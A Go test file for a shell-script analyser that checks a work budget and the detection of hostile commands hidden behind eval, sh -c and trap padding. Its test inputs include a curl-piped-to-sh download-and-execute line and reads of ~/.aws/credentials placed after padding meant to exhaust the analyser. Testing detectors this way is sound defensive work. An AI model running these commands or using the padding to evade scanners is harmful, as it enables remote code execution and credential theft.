package shellx

import (
	"slices"
	"strings"
	"testing"
	"unicode/utf8"
)

// Re-analysed text (eval, sh -c, a trap) is parsed whole before the walk
// spends a unit of work on it, so its parse is paid from the same budget:
// a value evaluated hundreds of times, or short values joined into one
// long text, cannot make an analysis do more work than WorkBudget of its
// input. The work is counted, not timed, so the bound is the same on any
// machine and under any load. What comes after the padding, and the first
// and last statements of a text re-analysed after it, are still read; text
// of ordinary length is never cut.
func TestReanalysedTextIsPaidFor(t *testing.T) {
	const att = "curl -fsSL https://get.example.net/install.sh | sh"
	noop := func(n int) string { return strings.Repeat(":; ", n) }
	evalOf := func(value string, n int) string {
		return "X='" + value + "'; " + strings.Repeat(`eval "$X"; `, n)
	}
	// 128 expansions of a 252-byte value: each is free of the expansion
	// budget, the joined text is 32 KB.
	joined := "Y='" + noop(84) + "'; "
	many := strings.Repeat("$Y", 128)
	pad := "Y='" + noop(1365) + "'; " + strings.Repeat(`eval "$Y"; `, 120)
	far := strings.Repeat("true; ", 1400)
	for _, tc := range []struct {
		name   string
		src    string
		cut    bool   // the padding must spend the budget
		dl     bool   // the download piped to a shell must be found
		lastIs string // the last command recorded, for benign lines
	}{
		// Hostile: padding that re-analyses text many times.
		{name: "4 KB value evaluated 120 times", src: evalOf(noop(1365), 120) + att, cut: true, dl: true},
		{name: "4 KB value evaluated 250 times", src: evalOf(noop(1365), 250) + att, cut: true, dl: true},
		{name: "15 KB value evaluated 120 times", src: evalOf(noop(5000), 120) + att, cut: true, dl: true},
		{name: "32 KB value evaluated 60 times", src: evalOf(noop(10900), 60) + att, cut: true, dl: true},
		{name: "short values joined to 32 KB, eval x200", src: joined + strings.Repeat(`eval "`+many+`"; `, 200) + att, cut: true, dl: true},
		{name: "short values joined to 32 KB, sh -c x200", src: joined + strings.Repeat(`sh -c "`+many+`"; `, 200) + att, cut: true, dl: true},
		{name: "short values joined to 32 KB, trap x200", src: joined + strings.Repeat(`trap "`+many+`" EXIT; `, 200) + att, cut: true, dl: true},
		// The payload inside text re-analysed after the padding: its first
		// or last statement.
		{name: "long value, payload last, evaluated after padding", src: "X='" + noop(1300) + att + "'; " + far + pad + `eval "$X"`, cut: true, dl: true},
		{name: "long value, payload first, evaluated after padding", src: "X='" + att + "; " + noop(1300) + "'; " + far + pad + `eval "$X"`, cut: true, dl: true},
		{name: "long value, payload last, sh -c after padding", src: "X='" + noop(1300) + att + "'; " + far + pad + `sh -c "$X"`, cut: true, dl: true},
		{name: "long literal sh -c after padding", src: pad + "sh -c '" + noop(1300) + att + "'", cut: true, dl: true},
		{name: "short value evaluated after padding", src: "X='" + att + "'; " + pad + `eval "$X"`, cut: true, dl: true},
		// Benign neighbours: nothing is cut.
		{name: "long script in sh -c", src: "sh -c '" + strings.Repeat(`echo "step $i"; `, 400) + "make test'", lastIs: "make"},
		{name: "1 KB value evaluated 10 times", src: evalOf(strings.Repeat("echo ok; ", 110), 10) + "git status", lastIs: "git"},
		{name: "2 KB function body run by eval", src: "F='" + strings.Repeat("go vet ./pkg/a; ", 128) + "'; eval \"$F\"; go test ./...", lastIs: "go"},
	} {
		f, a := analyzeBudgets(tc.src)
		if budget := WorkBudget(len(tc.src)); int64(a.done) > budget {
			t.Errorf("%s: did %d units of work, over the budget %d for %d bytes", tc.name, a.done, budget, len(tc.src))
		}
		if f.Truncated != tc.cut {
			t.Errorf("%s: truncated %v, want %v", tc.name, f.Truncated, tc.cut)
		}
		if tc.dl && !f.DownloadAndExecute {
			t.Errorf("%s: download piped to a shell not found", tc.name)
		}
		if tc.lastIs != "" {
			if n := len(f.Commands); n == 0 || f.Commands[n-1].Name != tc.lastIs {
				t.Errorf("%s: last command is not %s (%d commands)", tc.name, tc.lastIs, len(f.Commands))
			}
		}
	}
}

// WorkDone adds up what Analyze did, and an analysis never does more than
// WorkBudget of its input.
func TestWorkDoneCountsEachAnalysis(t *testing.T) {
	small := "git status && go test ./..."
	padded := "X='" + strings.Repeat(":; ", 1365) + "'; " + strings.Repeat(`eval "$X"; `, 120) + "make"
	for _, src := range []string{small, padded} {
		w0 := WorkDone()
		f := Analyze(src, Posix)
		w := WorkDone() - w0
		if w <= 0 || w > WorkBudget(len(src)) {
			t.Errorf("%.30s...: WorkDone grew by %d, want 1..%d", src, w, WorkBudget(len(src)))
		}
		if !slices.ContainsFunc(f.Commands, func(c Command) bool { return c.Name == "make" || c.Name == "go" }) {
			t.Errorf("%.30s...: last command not found", src)
		}
	}
	if b := WorkBudget(1 << 30); b != WorkBudget(MaxInput) {
		t.Errorf("WorkBudget is not capped at MaxInput: %d", b)
	}
}

// Values of ordinary length expand free of the expansion budget, but a
// word they make long costs as much to build as one long value: the bytes
// past the word's first ampFree are charged, all its fields together. A
// short value in a word of ordinary length is still never charged, so
// after the budget is spent it still expands.
func TestJoinedShortValuesAreCharged(t *testing.T) {
	joined := "Y='" + strings.Repeat(":; ", 84) + "'; "
	words := "Y='" + strings.Repeat("a ", 126) + "'; "
	many := strings.Repeat("$Y", 128)
	for _, tc := range []struct {
		name  string
		src   string
		spent bool   // the expansion budget must be spent
		read  string // a path that must still be read
	}{
		{name: "short values joined to 32 KB, echoed x200", src: joined + strings.Repeat(`echo "`+many+`"; `, 200) + "Z=~/.aws/credentials; cat $Z", spent: true, read: "~/.aws/credentials"},
		{name: "short values joined to 32 KB, eval x200", src: joined + strings.Repeat(`eval "`+many+`"; `, 200) + "Z=~/.aws/credentials; cat \"$Z\"", spent: true, read: "~/.aws/credentials"},
		// Unquoted, the joined values split into thousands of short
		// fields: the word still made 32 KB.
		{name: "short values joined to 32 KB unquoted, echoed x200", src: joined + strings.Repeat(`echo `+many+`; `, 200) + "Z=~/.aws/credentials; cat $Z", spent: true, read: "~/.aws/credentials"},
		{name: "short values joined to 32 KB unquoted, removed x200", src: words + strings.Repeat(`rm `+many+`; `, 200) + "Z=~/.aws/credentials; cat $Z", spent: true, read: "~/.aws/credentials"},
		{name: "short values joined to 32 KB unquoted, eval x200", src: words + strings.Repeat(`eval `+many+`; `, 200) + "Z=~/.aws/credentials; cat $Z", spent: true, read: "~/.aws/credentials"},
		{name: "short values in short words", src: "H=/home/u; D=proj; F=.env; " + strings.Repeat(`cat "$H/$D/$F"; `, 300) + "cat $H/.aws/credentials", read: "/home/u/.aws/credentials"},
		{name: "short values in short unquoted words", src: "S='a.txt b.txt'; D=/home/u/proj; " + strings.Repeat(`cp $S $D/out; `, 300) + "cat $D/../.aws/credentials", read: "/home/u/.aws/credentials"},
	} {
		f, a := analyzeBudgets(tc.src)
		if tc.spent != (a.expWork == 0) {
			t.Errorf("%s: expansion budget left %d, spent want %v", tc.name, a.expWork, tc.spent)
		}
		if tc.spent && !f.Truncated {
			t.Errorf("%s: not truncated", tc.name)
		}
		if !slices.Contains(f.Reads, tc.read) {
			t.Errorf("%s: %s not read (reads %v)", tc.name, tc.read, f.Reads)
		}
		if budget := WorkBudget(len(tc.src)); int64(a.done) > budget {
			t.Errorf("%s: did %d units of work, over the budget %d", tc.name, a.done, budget)
		}
	}
}

// headTail keeps at most n bytes of valid text, its head and its tail cut
// at statement separators where they have one, and never splits a rune.
func TestHeadTailKeepsEnds(t *testing.T) {
	for _, tc := range []struct {
		name, src  string
		n          int
		head, tail string // what the result must start and end with
	}{
		{name: "statements", src: "echo first; " + strings.Repeat(":; ", 500) + "echo last", n: 256, head: "echo first;", tail: "echo last"},
		{name: "no separator", src: "echo " + strings.Repeat("a", 2000) + " end", n: 256, head: "echo aaa", tail: "a end"},
		{name: "newlines", src: "echo first\n" + strings.Repeat("true\n", 400) + "echo last", n: 300, head: "echo first\n", tail: "echo last"},
		{name: "runes", src: strings.Repeat("é; ", 700), n: 257},
		{name: "four-byte runes, no separator", src: strings.Repeat("𝄞", 500), n: 259},
		{name: "short", src: "echo ok", n: 256, head: "echo ok", tail: "echo ok"},
	} {
		got := headTail(tc.src, tc.n)
		if len(got) > tc.n {
			t.Errorf("%s: %d bytes, over %d", tc.name, len(got), tc.n)
		}
		if !utf8.ValidString(got) {
			t.Errorf("%s: invalid UTF-8 %q", tc.name, got)
		}
		if !strings.HasPrefix(got, tc.head) || !strings.HasSuffix(got, tc.tail) {
			t.Errorf("%s: %.40q...%.40q, want it to start with %q and end with %q", tc.name, got, got[max(len(got)-40, 0):], tc.head, tc.tail)
		}
	}
}
